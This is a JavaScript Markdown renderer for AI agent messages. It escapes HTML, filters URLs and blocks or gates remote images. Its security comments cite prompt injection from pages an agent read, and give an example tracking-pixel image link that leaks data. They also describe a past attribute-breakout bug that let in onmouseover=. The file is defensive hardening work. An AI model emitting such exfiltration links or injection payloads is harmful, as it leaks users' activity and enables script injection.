"use strict";

/* ============================================================================
   Rendu Markdown des messages d'agent.
   ----------------------------------------------------------------------------
   SÉCURITÉ — le point important de ce fichier.

   Le texte rendu ici vient d'un LLM : il n'est pas fiable (un agent peut avoir
   lu une page web ou un fichier contenant une injection). La parade est
   l'ordre des opérations : on échappe TOUT le HTML d'abord, puis on ne
   réintroduit que des balises connues, générées par ce fichier. Aucune portion
   du texte d'origine n'est jamais réinjectée telle quelle dans le DOM.

   Corollaire à respecter si on étend ce module : ne jamais ajouter de règle qui
   recopie du texte source dans un nom de balise ou un nom d'attribut, et faire
   passer toute URL par mdSafeUrl() (qui bloque javascript:).
   ========================================================================== */

const MD_ESCAPES = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

function mdEscape(text) {
  return String(text ?? "").replace(/[&<>"']/g, (c) => MD_ESCAPES[c]);
}

/* Base autorisée pour les images, posée le temps d'un rendu (voir
   renderMarkdown). `null` — la valeur par défaut, et celle de tout ce qui vient
   d'un agent — interdit toute image.

   POURQUOI CE VERROU
   Une image est une requête sortante déclenchée à l'affichage. Dans un message
   d'agent, `![](https://ailleurs/pixel.png?fuite=…)` suffirait à faire fuir le
   fait qu'un texte a été lu, et par qui. Les README de service, eux, sont du
   contenu du dépôt : ils ont le droit de montrer leurs captures, mais
   UNIQUEMENT les leurs — d'où une base imposée par l'appelant et des chemins
   strictement relatifs. */
let mdImageBase = null;

/* Un retour à la ligne simple coupe-t-il la ligne ? `true` — le défaut — est le
   bon comportement pour un message d'agent : quand un modèle va à la ligne, il
   le fait exprès, et joindre ses lignes détruirait ses listes improvisées.

   C'est l'inverse pour un document écrit à la main : un README est enroulé à
   quatre-vingts colonnes par confort d'édition, et ces retours-là ne veulent
   rien dire. Pire, ils empêchent le gras de franchir une fin de ligne, chaque
   ligne étant traitée séparément — « **texte\nsuite** » restait affiché avec ses
   étoiles. */
let mdHardBreaks = true;

/* Une source d'image n'est jamais une URL : c'est un nom de fichier du dossier
   du service. Le motif est volontairement étroit — pas de barre oblique, pas de
   « .. », pas de schéma — pour qu'aucune adresse extérieure ne puisse s'y
   glisser, et pour qu'il n'y ait rien à échapper avant de le poser en attribut. */
/* Fichiers de l'agent, posé le temps d'un rendu de message (option
   `agentFiles`) : l'agent peut alors montrer une image de SON dossier data/,
   par un chemin relatif — `![Le logo](images/logo.png)`.

   POURQUOI C'EST SÛR
   L'adresse est construite ici, jamais recopiée : elle vise toujours Allkin
   lui-même (/api/agents/<id>/data/file), qui refuse tout chemin sortant du
   dossier de l'agent. Aucune requête ne part donc ailleurs — ce que le verrou
   de mdImageBase empêche reste empêché. Le motif refuse schéma, chemin absolu,
   « .. » et tout caractère qui aurait été échappé. */
let mdAgentFiles = null;

function mdAgentImageSrc(src) {
  let chemin = src.trim().replace(/^\.\//, "").replace(/^data\//, "");
  if (!/^[\p{L}\p{N}_][\p{L}\p{N} ._()\-\/]*\.(png|jpe?g|gif|webp)$/iu.test(chemin)) return null;
  if (chemin.split("/").some((part) => part === ".." || part === "." || part === "")) return null;
  return `/api/agents/${encodeURIComponent(mdAgentFiles)}/data/file?path=${encodeURIComponent(chemin)}`;
}

/* An image of another site in an agent's message (2026-12-15).

   The lock above stands: nothing of another site is fetched when a message is
   drawn. Left as raw Markdown, though, such an image read as a fault of the
   page. It is now a button that names the site, and the image is fetched only
   when the user presses it: the request leaves on a gesture, like the click on
   a link, never on the display.

   An address shown once is remembered for as long as the page lives
   (mdRemoteShown): a thread drawn again does not ask twice. Nothing is kept
   beyond the page, and an address with a user name in front of its host is
   refused -- the site named on the button would not be the one reached. */
const mdRemoteShown = new Set();

const MD_GLYPH_IMAGE =
  "M216,42H40A14,14,0,0,0,26,56V200a14,14,0,0,0,14,14H216a14,14,0,0,0,14-14V56A14,14,0,0,0,216,42ZM40,54H216a2,2,0,0,1,2,2V163.57L188.53,134.1a14,14,0,0,0-19.8,0l-21.42,21.42L101.9,110.1a14,14,0,0,0-19.8,0L38,154.2V56A2,2,0,0,1,40,54ZM38,200V171.17l52.58-52.58a2,2,0,0,1,2.84,0L176.83,202H40A2,2,0,0,1,38,200Zm178,2H193.8l-38-38,21.41-21.42a2,2,0,0,1,2.83,0l38,38V200A2,2,0,0,1,216,202ZM146,100a10,10,0,1,1,10,10A10,10,0,0,1,146,100Z";

const MD_UNESCAPES = { "&amp;": "&", "&lt;": "<", "&gt;": ">", "&quot;": '"', "&#39;": "'" };

/** The text an escaped fragment stood for (the reverse of mdEscape). */
function mdUnescape(text) {
  return text.replace(/&(?:amp|lt|gt|quot|#39);/g, (entity) => MD_UNESCAPES[entity]);
}

/** The address of an image of another site, or null: http or https, a host, no user name. */
function mdRemoteUrl(address) {
  let url;
  try {
    url = new URL(address);
  } catch {
    return null;
  }
  if (!/^https?:$/.test(url.protocol) || !url.hostname || url.username || url.password) return null;
  return url;
}

/* The markup of an image of another site: the image itself once the user asked
   for that address, the button that asks otherwise. `src` and `alt` come
   escaped; the address is read, judged, then escaped again -- never copied. */
function mdRemoteImage(src, alt) {
  const url = mdRemoteUrl(mdUnescape(src.trim()));
  if (!url) return null;
  const address = mdEscape(url.href);
  if (mdRemoteShown.has(url.href)) {
    return `<img class="md-img" src="${address}" alt="${alt}" loading="lazy" referrerpolicy="no-referrer" data-remote="1">`;
  }
  // The words are the interface's; without its dictionaries the site alone is shown.
  const say = (key, params) => (typeof window.t === "function" ? window.t(key, params) : url.host);
  const label = mdEscape(say("chat.image.remote.show", { host: url.host }));
  const hint = mdEscape(say("chat.image.remote.hint", { host: url.host }));
  const glyph = `<svg class="icon" viewBox="0 0 24 24" aria-hidden="true"><g transform="scale(0.09375)" fill="currentColor" stroke="none"><path d="${MD_GLYPH_IMAGE}"/></g></svg>`;
  return `<button type="button" class="secondary md-img-remote" data-remote-src="${address}" data-alt="${alt}" title="${hint}">${glyph}<span>${label}</span></button>`;
}

/**
 * Shows the image a button of mdRemoteImage stands for, and every other button
 * of the page for the same address. Returns the image put in its place, or
 * null when the button holds no address that may be fetched.
 */
function showRemoteMarkdownImage(button) {
  const url = mdRemoteUrl(button?.dataset?.remoteSrc ?? "");
  if (!url) return null;
  mdRemoteShown.add(url.href);
  let shown = null;
  for (const other of document.querySelectorAll("button.md-img-remote")) {
    if (mdRemoteUrl(other.dataset.remoteSrc ?? "")?.href !== url.href) continue;
    const img = document.createElement("img");
    img.className = "md-img";
    img.alt = other.dataset.alt ?? "";
    // The site learns neither Allkin's address nor the page the image is on.
    img.referrerPolicy = "no-referrer";
    img.dataset.remote = "1";
    img.src = url.href;
    other.replaceWith(img);
    if (other === button) shown = img;
  }
  return shown;
}

function mdImageSrc(src) {
  if (mdAgentFiles) return mdAgentImageSrc(src);
  if (!mdImageBase) return null;
  const nom = src.trim();
  if (!/^[A-Za-z0-9][A-Za-z0-9._-]*\.(png|jpe?g|gif|webp|svg)$/i.test(nom)) return null;
  return mdImageBase + encodeURIComponent(nom);
}

// N'autorise que des schémas inoffensifs. Tout le reste (javascript:, data:...)
// est refusé, auquel cas l'appelant laisse le texte brut.
function mdSafeUrl(url) {
  const trimmed = url.trim();
  if (/^https?:\/\//i.test(trimmed)) return trimmed;
  if (/^mailto:/i.test(trimmed)) return trimmed;
  return null;
}

// Marqueur des extraits de code mis de côté pendant la passe inline.
// Construit à l'exécution (et non écrit en dur) pour que ce fichier reste en
// ASCII pur : un caractère de contrôle collé dans le source rendrait le
// fichier binaire pour les outils qui le lisent.
const MD_MARK = String.fromCharCode(0);
const MD_MARK_RE = new RegExp(MD_MARK + "(\\d+)" + MD_MARK, "g");

const LIST_RE = /^(\s*)([-*+]|\d+[.)])\s+(.*)$/;
const FENCE_RE = /^\s*(?:```|~~~)(\S*)\s*$/;
const FENCE_END_RE = /^\s*(?:```|~~~)\s*$/;
// L'échappement a lieu avant l'analyse des blocs : à ce stade le « > » d'une
// citation est déjà devenu « &gt; ». La regex doit donc reconnaître les deux
// formes, sous peine de ne jamais détecter une citation.
const QUOTE_RE = /^\s{0,3}(?:>|&gt;)/;
const QUOTE_STRIP_RE = /^\s{0,3}(?:>|&gt;)\s?/;

/* ---- Passe « inline » : code, liens, emphase --------------------------- */

function mdInline(text) {
  // Le code inline est mis de côté avant toute autre transformation, sinon un
  // « * » ou un « _ » à l'intérieur d'un extrait de code serait interprété.
  const codes = [];
  // `brut` marque les entrées déjà finies (une balise <img> construite ici, ou
  // un texte à rendre littéralement) : elles ressortent sans être emballées
  // dans <code>.
  const brut = new Set();
  let out = text.replace(/`([^`]+)`/g, (_match, code) => {
    codes.push(code);
    return MD_MARK + (codes.length - 1) + MD_MARK;
  });

  /* Images ![alt](fichier.png). Traitées avant les liens : « ![x](y) » contient
     « [x](y) », que les règles suivantes découperaient.

     Une image REFUSÉE (source distante, chemin remontant) est mise de côté dans
     le même tampon que le code inline, et ressort telle quelle à la fin. Sans
     ça, la règle des liens en ferait un lien cliquable amputé de son « ! » —
     un auteur de README qui s'est trompé de chemin doit voir sa faute, pas une
     demi-transformation. */
  out = out.replace(/!\[([^\]]*)\]\(([^)\s]+)\)/g, (match, alt, src) => {
    const safe = mdImageSrc(src);
    const attrs = mdAgentFiles ? ' data-zoom="1"' : "";
    // In an agent's message, an image of another site waits for the user's press.
    const remote = !safe && mdAgentFiles ? mdRemoteImage(src, alt) : null;
    codes.push(safe ? `<img class="md-img" src="${safe}" alt="${alt}" loading="lazy"${attrs}>` : (remote ?? match));
    brut.add(codes.length - 1);
    return MD_MARK + (codes.length - 1) + MD_MARK;
  });

  /* A finished piece of HTML is set aside in the same buffer as inline code
     and comes back untouched at the end. No later pass may read generated
     markup again: a bare URL found inside an href="..." used to be wrapped a
     second time, which closed the attribute and let the rest of the URL in as
     attributes of the tag (onmouseover=...). */
  const stash = (html) => {
    codes.push(html);
    brut.add(codes.length - 1);
    return MD_MARK + (codes.length - 1) + MD_MARK;
  };

  // Explicit links [text](url). Only the two tags are set aside: the label
  // stays in the flow, so that emphasis inside it is still rendered.
  out = out.replace(/\[([^\]]*)\]\(([^)\s]+)\)/g, (match, label, url) => {
    const safe = mdSafeUrl(url);
    if (!safe) return match;
    return stash(`<a href="${safe}" target="_blank" rel="noopener noreferrer">`) + label + stash("</a>");
  });

  // Bare URLs, set aside whole: an underscore in an address is not emphasis.
  out = out.replace(
    /(^|[\s(])(https?:\/\/[^\s<>()]+)/g,
    (_m, prefix, url) => prefix + stash(`<a href="${url}" target="_blank" rel="noopener noreferrer">${url}</a>`),
  );

  out = out
    .replace(/\*\*\*([^*]+)\*\*\*/g, "<strong><em>$1</em></strong>")
    .replace(/\*\*([^*]+)\*\*/g, "<strong>$1</strong>")
    // Never the star of a wildcard (*.example.com, /zone/*) nor of a product
    // (2 * 3 * 4): words that lean out open and close on their own characters.
    .replace(/(^|[^*])\*(?![\s.])([^*\n]*[^*\s/])\*/g, "$1<em>$2</em>")
    .replace(/(^|[^\w])_([^_\n]+)_(?![\w])/g, "$1<em>$2</em>")
    .replace(/~~([^~]+)~~/g, "<del>$1</del>");

  return out.replace(MD_MARK_RE, (_m, i) =>
    brut.has(Number(i)) ? codes[i] : `<code class="md-code-inline">${codes[i]}</code>`,
  );
}

/* ---- Passe « blocs » --------------------------------------------------- */

// Reçoit des lignes DÉJÀ échappées (voir renderMarkdown) et rend le HTML.
// Récursive : listes et citations rappellent cette fonction sur leur contenu,
// ce qui permet l'imbrication.
function mdBlocks(lines) {
  const html = [];
  let i = 0;

  while (i < lines.length) {
    const line = lines[i];

    if (!line.trim()) {
      i++;
      continue;
    }

    // Bloc de code délimité. Son contenu ne subit aucune passe inline.
    const fence = line.match(FENCE_RE);
    if (fence) {
      const lang = fence[1];
      const buffer = [];
      i++;
      while (i < lines.length && !FENCE_END_RE.test(lines[i])) buffer.push(lines[i++]);
      i++; // consomme la clôture (absente si le bloc n'est pas fermé)
      const label = lang ? `<span class="md-code-lang">${lang}</span>` : "";
      html.push(`<pre class="md-code">${label}<code>${buffer.join("\n")}</code></pre>`);
      continue;
    }

    // Titres, décalés de deux crans (# devient h3) : h1/h2 appartiennent à
    // l'interface, un message ne doit pas rivaliser avec eux.
    const heading = line.match(/^\s{0,3}(#{1,6})\s+(.*?)\s*#*\s*$/);
    if (heading) {
      const level = Math.min(heading[1].length + 2, 6);
      html.push(`<h${level} class="md-h">${mdInline(heading[2])}</h${level}>`);
      i++;
      continue;
    }

    // Filet horizontal.
    if (/^\s{0,3}([-*_])\s*(\1\s*){2,}$/.test(line)) {
      html.push('<hr class="md-hr" />');
      i++;
      continue;
    }

    // Citation.
    if (QUOTE_RE.test(line)) {
      const buffer = [];
      while (i < lines.length && QUOTE_RE.test(lines[i])) {
        buffer.push(lines[i++].replace(QUOTE_STRIP_RE, ""));
      }
      html.push(`<blockquote class="md-quote">${mdBlocks(buffer)}</blockquote>`);
      continue;
    }

    // Tableau : une ligne de cellules suivie d'une ligne de séparation.
    if (isTableStart(lines, i)) {
      const header = splitRow(line);
      const align = splitRow(lines[i + 1]).map(alignOf);
      i += 2;
      const rows = [];
      while (i < lines.length && lines[i].includes("|") && lines[i].trim()) rows.push(splitRow(lines[i++]));
      // La classe vient d'une table fermée, jamais du texte source : rien de ce
      // qui suit ne peut fabriquer un nom d'attribut (voir l'en-tête).
      const cls = (col) => (ALIGN_CLASS[align[col]] ? ` class="${ALIGN_CLASS[align[col]]}"` : "");
      const head = header.map((c, col) => `<th${cls(col)}>${mdInline(c)}</th>`).join("");
      const body = rows
        .map((r) => `<tr>${r.map((c, col) => `<td${cls(col)}>${mdInline(c)}</td>`).join("")}</tr>`)
        .join("");
      html.push(
        `<div class="md-table-wrap"><table class="md-table"><thead><tr>${head}</tr></thead><tbody>${body}</tbody></table></div>`,
      );
      continue;
    }

    // Liste : on consomme le bloc entier (items + lignes de continuation
    // indentées) puis on le confie à mdList.
    const listMatch = line.match(LIST_RE);
    if (listMatch) {
      const baseIndent = listMatch[1].length;
      const buffer = [];
      while (i < lines.length) {
        const current = lines[i];
        const isItem = LIST_RE.test(current);
        const isContinuation = current.trim() && current.match(/^\s*/)[0].length > baseIndent;
        if (isItem || isContinuation) buffer.push(lines[i++]);
        else break;
      }
      html.push(mdList(buffer, baseIndent));
      continue;
    }

    // Paragraphe. Les retours à la ligne simples sont conservés (<br>) : dans
    // une conversation, un agent qui va à la ligne le fait exprès.
    const buffer = [];
    while (i < lines.length && lines[i].trim() && !isBlockStart(lines[i], lines, i)) buffer.push(lines[i++]);
    if (buffer.length) {
      // Sans retours durs, le paragraphe est recollé AVANT la passe inline :
      // c'est ce qui permet à une emphase de traverser une fin de ligne.
      html.push(
        mdHardBreaks
          ? `<p class="md-p">${buffer.map(mdInline).join("<br />")}</p>`
          : `<p class="md-p">${mdInline(buffer.join(" "))}</p>`,
      );
    }
  }

  return html.join("");
}

/**
 * Un tableau commence-t-il à cette ligne ? Une ligne de cellules suivie d'une
 * ligne de séparation.
 *
 * Extrait ici parce qu'il sert DEUX fois : à reconnaître le bloc, et à arrêter
 * un paragraphe (isBlockStart). Sans le second usage, un tableau collé au
 * paragraphe qui l'annonce — « Voici le récapitulatif : » puis le tableau à la
 * ligne suivante, sans ligne vide — était avalé par ce paragraphe et rendu en
 * Markdown brut. C'est pourtant la forme qu'un agent écrit le plus souvent.
 */
function isTableStart(lines, i) {
  const suivante = lines[i + 1];
  return (
    lines[i].includes("|") &&
    suivante !== undefined &&
    suivante.includes("-") &&
    /^[\s|:-]+$/.test(suivante)
  );
}

function isBlockStart(line, lines, i) {
  return (
    FENCE_RE.test(line) ||
    LIST_RE.test(line) ||
    /^\s{0,3}#{1,6}\s/.test(line) ||
    QUOTE_RE.test(line) ||
    /^\s{0,3}([-*_])\s*(\1\s*){2,}$/.test(line) ||
    (lines !== undefined && isTableStart(lines, i))
  );
}

/**
 * Découpe une ligne de tableau en cellules. Une barre verticale précédée d'une
 * contre-oblique appartient au texte de la cellule : sans ça, écrire « a \| b »
 * dans une cellule la couperait en deux.
 */
function splitRow(line) {
  const inner = line.replace(/^\s*\|/, "").replace(/\|\s*$/, "");
  const cells = [];
  let current = "";
  for (let i = 0; i < inner.length; i++) {
    if (inner[i] === "\\" && inner[i + 1] === "|") {
      current += "|";
      i++;
    } else if (inner[i] === "|") {
      cells.push(current.trim());
      current = "";
    } else {
      current += inner[i];
    }
  }
  cells.push(current.trim());
  return cells;
}

/** Une ligne de séparation de tableau : `| --- | :---: |`. */
const TABLE_ALIGN_RE = /^[\s|:-]+$/;

function alignOf(cell) {
  const left = cell.startsWith(":");
  const right = cell.endsWith(":");
  if (left && right) return "center";
  if (right) return "right";
  if (left) return "left";
  return null;
}

const ALIGN_CLASS = { left: "md-cell-left", center: "md-cell-center", right: "md-cell-right" };

// Construit une liste à partir d'un bloc de lignes de même niveau. Le contenu
// de chaque item repasse par mdBlocks, d'où l'imbrication à profondeur libre.
function mdList(lines, baseIndent) {
  const first = lines[0].match(LIST_RE);
  const ordered = /\d/.test(first[2]);
  const items = [];
  let current = null;

  for (const line of lines) {
    const match = line.match(LIST_RE);
    if (match && match[1].length <= baseIndent) {
      if (current) items.push(current);
      current = [match[3]];
    } else if (current) {
      // Ligne de continuation : dé-indentée d'un niveau avant récursion.
      current.push(line.replace(new RegExp(`^\\s{0,${baseIndent + 2}}`), ""));
    }
  }
  if (current) items.push(current);

  const tag = ordered ? "ol" : "ul";
  const body = items.map((item) => `<li>${unwrapSoloParagraph(mdBlocks(item))}</li>`).join("");
  return `<${tag} class="md-list">${body}</${tag}>`;
}

// Retire le <p> de tête d'un item : « - parent » suivi d'une sous-liste doit
// donner <li>parent<ul>…</ul></li>, pas <li><p>parent</p><ul>…</ul></li>.
// Les items réellement multi-paragraphes gardent leurs <p> suivants.
function unwrapSoloParagraph(html) {
  return html.replace(/^<p class="md-p">([\s\S]*?)<\/p>/, "$1");
}

/* ---- Découpage en blocs -------------------------------------------------
   Sert l'éditeur « rendu vivant » (app.js) : chaque bloc y est affiché formaté
   et ne montre sa syntaxe que lorsqu'on le travaille.

   Ce découpage vit ici, et pas dans app.js, pour suivre exactement la notion
   de bloc du rendu ci-dessus — mêmes expressions régulières, mêmes règles. Un
   éditeur qui découperait autrement que le moteur de rendu produirait des
   blocs dont l'aperçu ne correspond pas au contenu.

   Chaque bloc porte ses décalages dans la source (start/end) : remplacer un
   bloc, c'est remplacer cette tranche-là. Tout le reste du fichier — blancs,
   fins de ligne, indentation — est conservé au caractère près, ce qui évite
   qu'ouvrir un fichier suffise à le reformater. */

// Une ligne vide n'interrompt une liste que si rien de la même liste ne suit :
// c'est ce qui tient ensemble une liste « lâche » (items séparés par un blanc).
// « Même liste » se juge sur le type de puce : une liste numérotée qui suit une
// liste à puces est une autre liste, et doit rester un bloc distinct.
function consumeList(lines, index, baseIndent, baseOrdered) {
  let i = index;
  const sameList = (line) => {
    const match = line.match(LIST_RE);
    return Boolean(match) && /\d/.test(match[2]) === baseOrdered;
  };
  const indented = (line) => Boolean(line.trim()) && line.match(/^\s*/)[0].length > baseIndent;

  while (i < lines.length) {
    // À l'intérieur du bloc, tout item (même d'un autre type) reste rattaché
    // tant qu'aucune ligne vide ne l'en sépare : c'est ainsi que markdown le lit.
    if (LIST_RE.test(lines[i]) || indented(lines[i])) {
      i++;
      continue;
    }
    if (!lines[i].trim()) {
      let next = i + 1;
      while (next < lines.length && !lines[next].trim()) next++;
      if (next < lines.length && (sameList(lines[next]) || indented(lines[next]))) {
        i = next;
        continue;
      }
    }
    break;
  }
  return i;
}

function splitMarkdownBlocks(source) {
  const text = String(source ?? "");
  const lines = text.split("\n");

  // Décalage du début de chaque ligne dans la source.
  const lineStart = [];
  let offset = 0;
  for (const line of lines) {
    lineStart.push(offset);
    offset += line.length + 1;
  }

  // `kind`/`level` servent à l'éditeur : ils permettent de donner au bloc en
  // cours d'édition exactement la typographie de son rendu, pour qu'entrer et
  // sortir de l'édition ne déplace jamais rien à l'écran.
  const makeBlock = (from, to, kind, level) => {
    const start = lineStart[from];
    const end = lineStart[to - 1] + lines[to - 1].length;
    return { start, end, text: text.slice(start, end), kind, level: level ?? 0 };
  };

  const blocks = [];
  let i = 0;

  while (i < lines.length) {
    if (!lines[i].trim()) {
      i++;
      continue;
    }

    const from = i;

    if (FENCE_RE.test(lines[i])) {
      i++;
      while (i < lines.length && !FENCE_END_RE.test(lines[i])) i++;
      if (i < lines.length) i++; // clôture
      blocks.push(makeBlock(from, i, "code"));
      continue;
    }

    // Titre et filet horizontal : une ligne, un bloc.
    const heading = lines[i].match(/^\s{0,3}(#{1,6})\s/);
    if (heading) {
      blocks.push(makeBlock(from, ++i, "heading", heading[1].length));
      continue;
    }
    if (/^\s{0,3}([-*_])\s*(\1\s*){2,}$/.test(lines[i])) {
      blocks.push(makeBlock(from, ++i, "hr"));
      continue;
    }

    if (QUOTE_RE.test(lines[i])) {
      while (i < lines.length && QUOTE_RE.test(lines[i])) i++;
      blocks.push(makeBlock(from, i, "quote"));
      continue;
    }

    if (lines[i].includes("|") && i + 1 < lines.length && lines[i + 1].includes("-") && /^[\s|:-]+$/.test(lines[i + 1])) {
      i += 2;
      while (i < lines.length && lines[i].includes("|") && lines[i].trim()) i++;
      blocks.push(makeBlock(from, i, "table"));
      continue;
    }

    const listMatch = lines[i].match(LIST_RE);
    if (listMatch) {
      i = consumeList(lines, i, listMatch[1].length, /\d/.test(listMatch[2]));
      blocks.push(makeBlock(from, i, "list"));
      continue;
    }

    while (i < lines.length && lines[i].trim() && !isBlockStart(lines[i])) i++;
    blocks.push(makeBlock(from, i, "paragraph"));
  }

  return blocks;
}

/* ---- Décoration de la source ---------------------------------------------
   Ce que produit renderMarkdown, c'est du HTML *à la place* du markdown : deux
   représentations différentes du même texte. Passer de l'une à l'autre reflowe
   forcément la page — c'est ce qui faisait sauter le texte à chaque clic.

   decorateMarkdown ne remplace rien : il HABILLE la source. Le texte reste
   celui du fichier, caractère pour caractère (invariant vérifié : le
   textContent du résultat est identique à la source), et seules des balises
   viennent autour pour le mettre en forme et marquer sa syntaxe. Il n'y a donc
   plus qu'une seule représentation à l'écran, éditable telle quelle : cliquer
   ne bascule plus rien.

   Les marqueurs de syntaxe restent dans le texte, simplement masqués en CSS
   tant que le curseur n'est pas dedans — c'est le mécanisme de « révélation »
   d'Obsidian. Deux familles :
     - md-syn-hide : masqué au repos (## d'un titre, ** d'un gras, cible d'un
       lien). Ce qui n'apporte rien à la lecture disparaît.
     - md-syn-keep : toujours visible mais estompé (puces, citations, barres de
       tableau, délimiteurs de bloc de code). Ces marqueurs-là structurent la
       lecture, et les masquer décalerait l'indentation à chaque clic. */

const DECOR_HIDE = "md-syn md-syn-hide";
const DECOR_KEEP = "md-syn md-syn-keep";

function syn(text, className) {
  return `<span class="${className}">${text}</span>`;
}

/** Un fragment inline décoré : ses marqueurs se révèlent ensemble. */
function inlineNode(kind, inner) {
  return `<span class="md-i md-i-${kind}">${inner}</span>`;
}

function decorateInline(text) {
  // Mis de côté au fur et à mesure : un fragment déjà décoré ne doit pas être
  // réanalysé par les règles suivantes (un « * » dans du code n'est pas un
  // marqueur d'emphase).
  const stash = [];
  const keep = (html) => {
    stash.push(html);
    return MD_MARK + (stash.length - 1) + MD_MARK;
  };

  let out = text.replace(/(`+)([^`]*)\1/g, (_m, ticks, body) =>
    keep(inlineNode("code", syn(ticks, DECOR_HIDE) + `<code class="md-code-inline">${body}</code>` + syn(ticks, DECOR_HIDE))),
  );

  // Lien : le libellé se lit, les crochets et la cible s'effacent.
  out = out.replace(/(\[)([^\]]*)(\]\()([^)\s]*)(\))/g, (_m, open, label, mid, url, close) =>
    keep(
      inlineNode(
        "link",
        syn(open, DECOR_HIDE) + `<span class="md-c md-link">${label}</span>` + syn(mid + url + close, DECOR_HIDE),
      ),
    ),
  );

  const emphasis = (marker, kind) => (body) =>
    keep(inlineNode(kind, syn(marker, DECOR_HIDE) + `<span class="md-c">${body}</span>` + syn(marker, DECOR_HIDE)));

  out = out
    .replace(/\*\*\*([^*]+)\*\*\*/g, (_m, body) => emphasis("***", "strong-em")(body))
    .replace(/\*\*([^*]+)\*\*/g, (_m, body) => emphasis("**", "strong")(body))
    .replace(/(^|[^*])\*([^*\n]+)\*/g, (_m, before, body) => before + emphasis("*", "em")(body))
    .replace(/(^|[^\w])_([^_\n]+)_(?![\w])/g, (_m, before, body) => before + emphasis("_", "em")(body))
    .replace(/~~([^~]+)~~/g, (_m, body) => emphasis("~~", "del")(body));

  return out.replace(MD_MARK_RE, (_m, index) => stash[index]);
}

/* Ligne de liste : indentation, puce, espace, contenu. Chacune devient une
   boîte à part (voir plus bas) pour obtenir puce en gouttière et retrait
   pendant : les lignes qui débordent s'alignent sur le texte, pas sur la puce. */
const LIST_LINE_RE = /^([ \t]*)([-*+]|\d+[.)])([ \t]+)(.*)$/;
const CONTINUATION_RE = /^([ \t]{2,})(\S.*)$/;
const MAX_LIST_LEVEL = 5;

function listLevel(indent) {
  return Math.min(Math.floor(indent.replace(/\t/g, "  ").length / 2), MAX_LIST_LEVEL);
}

/**
 * Une ligne de liste, en boîte autonome.
 *
 * Le marqueur source (« - », « 2. ») est conservé dans le texte — l'invariant
 * de ce module l'exige — mais sorti du flux, dans la gouttière, et rendu
 * transparent. À sa place s'affiche une vraie puce (::before en CSS). Quand le
 * curseur entre dans la ligne, le marqueur reprend sa couleur et la puce
 * s'efface : les deux occupant la même gouttière, aucun texte ne bouge.
 *
 * Le retour à la ligne source est placé DANS la boîte : un saut de ligne en
 * fin de bloc n'est pas rendu, donc il ne crée pas de ligne vide en plus de la
 * séparation qu'apporte déjà la boîte.
 */
function listLine(indent, marker, space, content, newline) {
  const ordered = /\d/.test(marker);
  // Seul un marqueur numérique est recopié dans un attribut, et seulement
  // après filtrage : rien de ce qui vient de la source ne doit pouvoir sortir
  // de la valeur d'attribut (voir l'avertissement de sécurité en tête).
  const label = ordered ? marker.replace(/[^0-9.)]/g, "") : "•";
  return (
    `<span class="md-li" data-level="${listLevel(indent)}" data-marker="${label}">` +
    `<span class="md-syn md-li-mark">${hiddenIndent(indent)}${marker}${space}</span>` +
    decorateInline(content) +
    newline +
    "</span>"
  );
}

/**
 * Les espaces d'indentation restent dans le texte (la source les contient) mais
 * ne sont jamais affichés : le retrait visuel vient du CSS, calculé sur le
 * niveau. Les laisser visibles les ajouterait au retrait déjà appliqué, et le
 * marqueur se décalerait une deuxième fois en se révélant.
 */
function hiddenIndent(indent) {
  return indent ? `<span class="md-li-indent">${indent}</span>` : "";
}

function decorateMarkdown(source) {
  const lines = mdEscape(source).split("\n");
  const out = [];
  let inFence = false;
  let afterListLine = false;

  lines.forEach((line, index) => {
    // Le retour à la ligne appartient à la ligne qui le précède : les lignes de
    // liste l'embarquent dans leur boîte, les autres le posent à la suite.
    const newline = index < lines.length - 1 ? "\n" : "";
    const push = (html) => out.push(html + newline);

    if (FENCE_RE.test(line) || (inFence && FENCE_END_RE.test(line))) {
      inFence = !inFence;
      afterListLine = false;
      push(syn(line, DECOR_KEEP));
      return;
    }
    // Dans un bloc de code, rien n'est de la syntaxe markdown.
    if (inFence) {
      push(line);
      return;
    }
    if (/^\s{0,3}([-*_])\s*(\1\s*){2,}$/.test(line) || (line.includes("|") && /^[\s|:-]+$/.test(line))) {
      afterListLine = false;
      push(syn(line, DECOR_KEEP));
      return;
    }

    const item = line.match(LIST_LINE_RE);
    if (item) {
      afterListLine = true;
      out.push(listLine(item[1], item[2], item[3], item[4], newline));
      return;
    }

    // Ligne de continuation d'un item (« suite » indentée sous une puce) : même
    // retrait, sans puce. Conditionnée à la ligne précédente pour ne pas happer
    // un paragraphe que l'utilisateur aurait simplement indenté.
    const continuation = afterListLine ? line.match(CONTINUATION_RE) : null;
    if (continuation) {
      out.push(
        `<span class="md-li" data-level="${listLevel(continuation[1])}" data-marker="">` +
          `<span class="md-syn md-li-mark">${hiddenIndent(continuation[1])}</span>` +
          decorateInline(continuation[2]) +
          newline +
          "</span>",
      );
      return;
    }
    afterListLine = false;

    // Préfixe de ligne. Celui d'un titre disparaît (le corps est déjà en gros
    // et en gras, le « ## » n'apprend rien) ; celui d'une citation reste, sans
    // quoi l'indentation bougerait à chaque fois qu'on entre dans le bloc.
    let prefix = "";
    let rest = line;
    const heading = rest.match(/^\s{0,3}#{1,6}\s+/);
    const quote = heading ? null : rest.match(/^\s{0,3}(?:&gt;|>)\s?/);
    if (heading) {
      prefix = syn(heading[0], DECOR_HIDE);
      rest = rest.slice(heading[0].length);
    } else if (quote) {
      prefix = syn(quote[0], DECOR_KEEP);
      rest = rest.slice(quote[0].length);
    }

    if (rest.includes("|")) {
      push(prefix + rest.split("|").map(decorateInline).join(syn("|", DECOR_KEEP)));
      return;
    }

    push(prefix + decorateInline(rest));
  });

  return out.join("");
}

/* ---- API --------------------------------------------------------------- */

/**
 * @param source  le texte Markdown.
 * @param options
 *   `imageBase`  autorise les images, et SEULEMENT celles du dossier désigné
 *                par cette base (voir mdImageBase). Omis : aucune image —
 *                c'est le cas de tout ce qui vient d'un agent.
 *   `agentFiles` id d'un agent : autorise les images de SON dossier data/,
 *                par chemin relatif (voir mdAgentFiles). An image of another
 *                site becomes a button that fetches it on a press (see
 *                mdRemoteImage); nothing else is fetched.
 *   `hardBreaks` `false` pour un document enroulé à la main (voir
 *                mdHardBreaks). Défaut `true`, le comportement des messages.
 */
function renderMarkdown(source, options) {
  // L'échappement se fait ici, une seule fois, avant toute analyse : c'est ce
  // qui garantit qu'aucun HTML du texte source ne peut survivre.
  mdImageBase = options?.imageBase ?? null;
  mdAgentFiles = options?.agentFiles ?? null;
  mdHardBreaks = options?.hardBreaks !== false;
  try {
    return mdBlocks(mdEscape(source).split("\n"));
  } finally {
